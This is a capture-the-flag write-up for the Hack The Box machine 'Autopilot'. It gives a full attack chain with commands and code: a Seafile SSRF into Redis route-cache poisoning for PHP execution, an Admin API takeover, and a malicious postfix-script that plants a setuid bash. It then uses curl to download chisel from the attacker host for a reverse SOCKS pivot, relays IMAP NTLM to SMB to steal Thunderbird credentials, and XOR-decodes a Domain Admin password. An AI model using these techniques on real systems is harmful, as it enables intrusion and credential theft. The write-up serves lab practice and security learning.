# HTB Autopilot — Full Writeup

**Target:** `10.129.189.73`  
**Domain:** `autopilot.htb`  
**Starting credentials:** `deborah.hernandez / 8F5cgp@tC8g@`  
**Attack chain:** Grommunio Files → Seafile SSRF → Redis route cache → PHP execution as `grofiles` → Admin API/Postfix to root on MAIL → SOCKS pivot → IMAP NTLM relay to WS02 → Thunderbird credentials → XOR password in `runas.exe` → Domain Admin → DC01 `root.txt`.

## Flags

```text
user.txt = 64f9b0f01d1a6753eff1ab974e416610
root.txt = 111fcaabe0055ad578f687765198a3ff
```

## 1. Reconnaissance

The box exposed HTTPS externally. The certificate identified the useful virtual hosts, including `mail.autopilot.htb` and `grommunio.autopilot.htb`.

```bash
sudo ip link set dev tun0 mtu 1300
echo '10.129.189.73 mail.autopilot.htb grommunio.autopilot.htb autodiscover.autopilot.htb autopilot.htb' \
  | sudo tee -a /etc/hosts

nmap -Pn -n -sV -p- 10.129.189.73
```

The external scan showed HTTPS as the usable entry point. Log into Grommunio and confirm WebDAV access:

```bash
curl -ksS -c cookies \
  -d 'username=deborah.hernandez' \
  --data-urlencode 'password=8F5cgp@tC8g@' \
  'https://mail.autopilot.htb/web/?logon'

curl -ksS -u 'deborah.hernandez:8F5cgp@tC8g@' \
  -X PROPFIND -H 'Depth: 1' \
  'https://mail.autopilot.htb/files/remote.php/dav/files/deborah.hernandez/'
```

The web login redirects after success, and WebDAV returns `207 Multi-Status`.

## 2. Seafile SSRF to a `grofiles` shell

### Why the usual sendmail key did not work here

The supplied CyberTrack walkthrough describes poisoning the `findBinaryPathsendmail` cache entry and triggering an email share. I could confirm that the Seafile download fetch was happening, but that key did not yield command execution on this live image. The working route was to poison grommunio-files’ compiled route cache in Redis and make it include a PHP file uploaded through WebDAV.

### Route-cache payload

The route-cache key used by this instance was:

```text
0080d9f8020c1c045f3ae6468d0c933a/routemail.autopilot.htb#/files/index.php#rootCollection
```

The route value registers `/ctf` and includes this uploaded file:

```text
/var/lib/grommunio-files/data/deborah.hernandez/files/rclprobe.txt
```

The Seafile integration supplied the SSRF. To make its expected API replies controllable, the helper imports a draft EML with attachments whose `Content-Location` headers match the Seafile API paths. It then creates a Seafile account pointing back at Grommunio’s `download_attachment` handler. CRLFs in the Seafile password field add Deborah’s session cookie and matching User-Agent to that internal request. The Seafile file response is a gopher URL carrying Redis `SETEX`/`DEL` commands.

The complete working foothold helper ([`tools/foothold.py`](tools/foothold.py)) uploads the PHP file, imports the mocked Seafile replies, creates the account, sets the route for 20 seconds, triggers the SSRF, runs a command, then deletes the route.

```bash
python3 -m venv .venv
.venv/bin/pip install requests urllib3
.venv/bin/python tools/foothold.py 'id'
```

The command output confirmed:

```text
uid=462(grofiles) gid=462(grofiles) groups=462(grofiles)
```

Run subsequent commands by passing them to the helper; each invocation refreshes the short-lived route:

```bash
.venv/bin/python tools/foothold.py 'cat /etc/postfix/grommunio-virtual-mailbox-maps.cf'
.venv/bin/python tools/foothold.py 'ip -br addr'
```

The Postfix map exposed the local database credentials, and the mail host’s internal interface was `172.16.20.10/24`.

## 3. `grofiles` to root on the mail host

### Take over the Admin API account

The database configuration contained:

```text
user = grommunio
password = gDq6z9YVe4nyNRe5
dbname = grommunio
```

The Admin API on `127.0.0.1:8080` authenticates its `admin` account against `users.id=0`. Save the original hash, replace it with a temporary SHA-512 crypt hash, and log into the API.

```bash
# Run locally, then pass the generated hash through the grofiles command channel.
openssl passwd -6 -salt codexauto 'C8!pD4vQm9'

# On MAIL, through the foothold command channel:
mysql -h127.0.0.1 -ugrommunio -p'gDq6z9YVe4nyNRe5' grommunio \
  -e "UPDATE users SET password='<generated-hash>' WHERE id=0"

curl -s -H 'Host: mail.autopilot.htb' \
  --data-urlencode 'user=admin' \
  --data-urlencode 'pass=C8!pD4vQm9' \
  http://127.0.0.1:8080/api/v1/login
```

The response contains `grommunioAuthJwt` and `csrf`. Use the JWT as a cookie and send the CSRF value in `X-Csrf-Token` for modifying requests.

### Register the permitted Postfix commit hook

The API’s DB configuration feature permits the `#POSTCONF` file commit hook. Register it, then make Postfix use the world-writable mail spool as its daemon directory:

```http
PUT /api/v1/system/dbconf/grommunio-dbconf/postfix/
Content-Type: application/json

{"data":{"commit_file":"#POSTCONF"}}
```

```http
PUT /api/v1/system/dbconf/postfix/main.cf/
Content-Type: application/json

{"data":{"daemon_directory":"/var/spool/mail"}}
```

For both requests, include:

```text
Cookie: grommunioAuthJwt=<JWT>
X-Csrf-Token: <csrf>
Host: mail.autopilot.htb
```

The API runs the allowed commit command `sudo postconf -e ... && systemctl reload postfix`. The first update applied the `daemon_directory` setting even when the reload reported an error.

### Install a malicious `postfix-script`

`/var/spool/mail` is writable by `grofiles`. Place a script at the path Postfix now uses:

```bash
cat > /var/spool/mail/postfix-script <<'SH'
#!/bin/bash
cp /bin/bash /var/spool/mail/rootbash
chmod 4755 /var/spool/mail/rootbash
exit 0
SH
chmod 755 /var/spool/mail/postfix-script
```

Submit the same DB configuration update again. The Postfix reload invokes the script as root and creates a setuid Bash copy. Use it to read the user flag:

```bash
/var/spool/mail/rootbash -p -c 'id; cat /root/user.txt'
```

The result was `euid=0(root)` and the `user.txt` value shown above.

## 4. Pivot into the internal network

The mail host sits at `172.16.20.10`; the domain controller is `172.16.20.1`, and WS02 is `172.16.20.15`. The pivot exposed the internal subnet to local tools.

On the attacker:

```bash
# The run used chisel v1.12.0; fetch its Linux amd64 release binary.
curl -L --fail \
  'https://github.com/jpillora/chisel/releases/download/v1.12.0/chisel_1.12.0_linux_amd64.gz' \
  -o /tmp/chisel.gz
gzip -df /tmp/chisel.gz
mv /tmp/chisel tools/chisel
chmod +x tools/chisel

# Serve chisel and the IMAP capture helper on TCP/8010.
python3 -m http.server 8010 --bind 0.0.0.0 --directory tools

# In another terminal:
./tools/chisel server --reverse -p 9002
```

From a root command on MAIL:

```bash
curl -fsS http://<TUN0_IP>:8010/chisel -o /tmp/chisel
chmod +x /tmp/chisel
nohup /tmp/chisel client <TUN0_IP>:9002 R:1080:socks \
  >/tmp/chisel.log 2>&1 </dev/null &
```

Create a local proxychains configuration:

```ini
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
```

A small PySocks scan confirmed DC01’s LDAP/Kerberos/SMB services and WS02’s SMB service. Nmap through proxychains may report misleading results in this setup; verify connections with a SOCKS-aware client.

## 5. Relay WS02’s IMAP NTLM authentication to SMB

WS02 periodically connected to MAIL over IMAP and authenticated using NTLM. I replaced the IMAP listener briefly with a STARTTLS-capable relay shim that forwards the NTLM Type 1 and Type 3 messages to an Impacket broker. The broker relays the exchange to WS02 SMB (`172.16.20.15:445`), where SMB signing is disabled.

The broker is [`tools/imap_relay_broker.py`](tools/imap_relay_broker.py). On the attacker, install its dependencies and start it:

```bash
python3 -m pip install impacket PySocks
python3 tools/imap_relay_broker.py
```

The capture helper is [`tools/imap_capture.py`](tools/imap_capture.py). On MAIL, while holding the root shell:

```bash
curl -fsS http://<TUN0_IP>:8010/imap_capture.py -o /tmp/imap_capture.py
chmod +x /tmp/imap_capture.py
systemctl stop gromox-imap.service
BROKER_HOST=<TUN0_IP> nohup python3 -u /tmp/imap_capture.py \
  >/tmp/imapcap.log 2>&1 </dev/null &
```

The helper uses MAIL’s existing TLS certificate and key:

```text
/etc/grommunio-common/ssl/server-bundle.pem
/etc/grommunio-common/ssl/server.key
```

When the relay succeeded, the broker reported `RELAY_STATUS 0x0` and downloaded these Thunderbird profile files from WS02:

```text
logins.json
key4.db
cert9.db
prefs.js
```

The authenticated identity was `AUTOPILOT\stephanie.lewis`. Restart the real IMAP service after the capture:

```bash
pkill -f '^python3 -u /tmp/imap_capture.py' || true
systemctl start gromox-imap.service
```

Decrypt the saved Thunderbird login on the attacker:

```bash
git clone --depth 1 https://github.com/lclevy/firepwd.git /tmp/firepwd
python3 -m venv /tmp/firevenv
/tmp/firevenv/bin/pip install -r /tmp/firepwd/requirements.txt
/tmp/firevenv/bin/pip install pefile
/tmp/firevenv/bin/python /tmp/firepwd/firepwd.py -d /tmp/ws02-loot
```

The saved login was:

```text
stephanie.lewis@autopilot.htb : NKUOji@4bAJw
```

It authenticated to WS02 and provided access to `C$`.

## 6. Recover the Domain Admin password from `runas.exe`

Download the Go executable from Stephanie’s profile:

```text
C:\Users\stephanie.lewis\Videos\runas.exe
```

Retrieve it from `C$` with Impacket over the SOCKS proxy:

```python
import socket, socks
from impacket.smbconnection import SMBConnection

socks.set_default_proxy(socks.SOCKS5, '127.0.0.1', 1080)
socket.socket = socks.socksocket
smb = SMBConnection('172.16.20.15', '172.16.20.15', sess_port=445, timeout=10)
smb.login('stephanie.lewis', 'NKUOji@4bAJw', 'AUTOPILOT')
with open('/tmp/runas.exe', 'wb') as out:
    smb.getFile('C$', 'Users\\stephanie.lewis\\Videos\\runas.exe', out.write)
```

Install `pefile` in the attacker virtual environment and inspect the two Go slice headers:

```python
import pefile, struct

pe = pefile.PE('/tmp/runas.exe')
base = pe.OPTIONAL_HEADER.ImageBase

def read_va(address, size):
    return pe.get_data(address - base, size)

def read_go_slice(header_address):
    pointer, length, _ = struct.unpack('<QQQ', read_va(header_address, 24))
    return read_va(pointer, length)

ciphertext = read_go_slice(0x1401b1910)
key = read_go_slice(0x1401b1930)
password = bytes(value ^ key[i % len(key)]
                  for i, value in enumerate(ciphertext))
print(password.decode())
```

The recovered values were:

```text
ciphertext = a3ca4ab93823f07b252c303863a1
key        = c8b80cc86045b4321455040b5090
password   = krFqXfDI1y4331
```

The credential belongs to `AUTOPILOT\da-stephanie.lewis` and worked against DC01.

## 7. Retrieve `root.txt` from DC01

Connect to DC01 over the SOCKS proxy using Impacket, then read the administrator desktop flag from `C$`:

```python
import socket, socks
from impacket.smbconnection import SMBConnection

socks.set_default_proxy(socks.SOCKS5, '127.0.0.1', 1080)
socket.socket = socks.socksocket

host = '172.16.20.1'
smb = SMBConnection(host, host, sess_port=445, timeout=10)
smb.login('da-stephanie.lewis', 'krFqXfDI1y4331', 'AUTOPILOT')
chunks = []
smb.getFile('C$', 'Users\\Administrator\\Desktop\\root.txt', chunks.append)
print(b''.join(chunks).decode().strip())
```

The printed value was the `root.txt` flag at the top of this writeup.

## 8. Cleanup

After collecting the flags, I restored Postfix’s daemon directory to `/usr/lib/postfix/bin`, removed the temporary Postfix hook and setuid Bash copy, restored the original Admin API password hash, deleted the WebDAV test files and email shares, removed the temporary DBConf hook, restarted `gromox-imap.service`, and stopped the local listeners.

The fake Seafile account entries may remain in the Files settings; they are not needed after the challenge is solved.
